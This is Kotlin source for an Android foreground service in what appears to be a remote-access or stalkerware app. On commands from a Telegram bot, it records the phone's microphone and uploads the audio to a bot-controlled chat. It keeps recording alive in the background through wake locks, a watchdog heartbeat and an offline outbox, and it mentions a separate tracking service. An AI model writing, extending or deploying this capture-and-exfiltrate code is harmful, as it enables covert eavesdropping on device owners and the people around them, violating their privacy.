package com.hellbuilder.app.modules.remotemic

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.NativeCapture
import com.hellbuilder.app.MainActivity
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram

// Camera module.
//
// Android 11+ refuses to let an app create a camera foreground service while it
// is in the background, so the service is started from the app's own screen
// ("جهّز الكاميرا") and then stays alive with its own notification. A /photo from
// the bot only asks that already-running service to take the picture.
class MicService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    // Type mask from a permission the app really holds, otherwise Android 14
    // rejects the whole startForeground call.
    private fun typeMask(): Int {
        if (Build.VERSION.SDK_INT < 29) return 0
        // The microphone type only when the app is visible or the broker made it so,
        // never merely because RECORD_AUDIO is granted: a background start with
        // this type is refused on Android 14 and blocks the restart entirely.
        if (!visible) return 0
        return if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
            ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
        } else {
            0
        }
    }

    private var visible = false

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        visible = intent?.getBooleanExtra("visible", false) == true
        val action = intent?.action ?: "prepare"
        if (action == "stop") {
            stopSelf()
            return START_NOT_STICKY
        }
        if (action == "capture" || action == "record") {
            // Android mutes the microphone for an app in the background unless it
            // holds a microphone foreground service. Promote before recording, so a
            // recording started after the prepared service died is not silent.
            createChannel()
            try {
                if (Build.VERSION.SDK_INT >= 29) {
                    ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), typeMask())
                } else {
                    startForeground(com.hellbuilder.app.Notif.ID, notification(""))
                }
                prefs().edit().putBoolean("mic_ready", true).putString("module_error_remotemic", "").apply()
                markReady(true)
            } catch (e: Exception) {
                prefs().edit().putString("module_error_remotemic", "مش قادر أخلّي الخدمة في المقدمة: " + (e.message ?: "")).apply()
            }
            Thread { captureAndSend() }.start()
            return START_STICKY
        }
        // prepare: become a foreground service while the app is on screen
        createChannel()
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            } else {
                startForeground(com.hellbuilder.app.Notif.ID, notification(""))
            }
            prefs().edit().putBoolean("mic_ready", true).putString("module_error_remotemic", "").apply()
            markReady(true)
            handler.removeCallbacks(beatTick)
            handler.post(beatTick)
        } catch (e: Exception) {
            prefs().edit().putBoolean("mic_ready", false)
                .putString("module_error_remotemic", "مش قادر أجهّز المايك: " + (e.message ?: "")).apply()
            stopSelf()
            return START_NOT_STICKY
        }
        return START_STICKY
    }

    override fun onDestroy() {
        handler.removeCallbacks(beatTick)
        prefs().edit().putBoolean("mic_ready", false).apply()
        markReady(false)
        // Detach from the shared notification instead of removing it: another
        // service may still be running and using the same one.
        try {
            stopForeground(STOP_FOREGROUND_DETACH)
        } catch (e: Exception) {
        }
        com.hellbuilder.app.Notif.cancelIfIdle(this)
        super.onDestroy()
    }

    private val handler = android.os.Handler(android.os.Looper.getMainLooper())
    // Says "this service is alive" so the watchdog can tell a prepared service
    // from one the phone's battery manager killed.
    private val beatTick = object : Runnable {
        override fun run() {
            prefs().edit().putLong("mic_beat", System.currentTimeMillis()).apply()
            markReady(true)
            handler.postDelayed(this, 3 * 60 * 1000L)
        }
    }

    private fun prefs() = getSharedPreferences("hell", MODE_PRIVATE)

    // SharedPreferences are cached per process, so the tracking service in :m_track
    // cannot see a flag this process writes. The marker file can be seen by every
    // process, which is what makes /mic and /photo know the sensor is prepared.
    private fun readyFile(): java.io.File = java.io.File(filesDir, "mic_ready")

    private fun markReady(on: Boolean) {
        try {
            if (on) readyFile().writeText(System.currentTimeMillis().toString()) else readyFile().delete()
        } catch (e: Exception) {
        }
    }

    private fun captureAndSend() {
        val seconds = prefs().getInt("mic_seconds", 10)
        // A partial wake lock so the recording is not cut short when the screen is
        // off and the phone decides to sleep mid-recording.
        val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
        var wl: android.os.PowerManager.WakeLock? = null
        try {
            wl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "hell:mic")
            wl.acquire((seconds * 1000L) + 30000L)
        } catch (e: Exception) {
        }
        try {
            captureInner(seconds)
        } finally {
            try {
                if (wl != null && wl.isHeld) wl.release()
            } catch (e: Exception) {
            }
            try {
                java.io.File(filesDir, "capture_done").writeText(System.currentTimeMillis().toString())
            } catch (e: Exception) {
            }
        }
    }

    private fun captureInner(seconds: Int) {
        val prefs = prefs()
        val token = prefs.getString("bot_token", "") ?: ""
        val chat = prefs.getString("bot_chat", "") ?: ""
        val t = Telegram(token, chat)
        if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            t.sendText("مفيش صلاحية المايك.")
            return
        }
        val f = NativeCapture.audio(this, seconds)
        if (f == null) {
            // Name the cause instead of saying "empty file" for everything: a muted
            // microphone, a recorder that never started and a 0.2 s clip are three
            // different problems.
            val why = if (NativeCapture.lastAudioError.isEmpty()) "مفيش سبب مسجل" else NativeCapture.lastAudioError
            prefs.edit().putString("module_error_remotemic", "التسجيل فشل: " + why).apply()
            t.sendText("التسجيل فشل: " + why +
                "\nجرّب /mic والتطبيق مفتوح مرة واحدة: لو اشتغل يبقى النظام بيكتم المايك للتطبيق وهو في الخلفية.")
            return
        }
        val size = f.length()
        val durSec = NativeCapture.lastAudioDurationMs / 1000.0
        val peak = NativeCapture.lastAudioPeak
        val fmt = NativeCapture.lastAudioFormat
        val attempts = NativeCapture.lastAudioAttempts
        var caption = "تسجيل " + String.format(java.util.Locale.US, "%.1f", durSec) + " ثانية — " + size + " بايت — " + fmt +
            " — أعلى مستوى صوت " + peak + "/32767"
        if (attempts > 1) caption = caption + "\n(محاولة 2 — الأولى كانت ساكتة أو فاضية)"
        var sent = false
        var queued = false
        try {
            sent = t.sendFile("audio", f, caption)
            if (!sent) {
                queued = com.hellbuilder.app.Outbox.enqueue(this, "audio", f, caption)
            }
        } finally {
            f.delete()
        }
        if (!sent && queued) {
            t.sendText("مفيش نت دلوقتي. التسجيل محفوظ وهيتـبعت لوحده أول ما الشبكة ترجع.")
        }
        prefs.edit()
            .putString("module_config_last_mic", "{\"ts\":" + System.currentTimeMillis() + ",\"seconds\":" + seconds + ",\"bytes\":" + size + ",\"sent\":" + sent + ",\"durMs\":" + NativeCapture.lastAudioDurationMs + ",\"peak\":" + peak + ",\"attempts\":" + attempts + "}")
            .putString("module_error_remotemic", if (sent) "" else "التسجيل اتسجل بس مفيش بوت يبعته")
            .apply()
    }

    private fun createChannel() {
        com.hellbuilder.app.Notif.ensure(this)
    }

    private fun notification(text: String): Notification = com.hellbuilder.app.Notif.build(this)
}
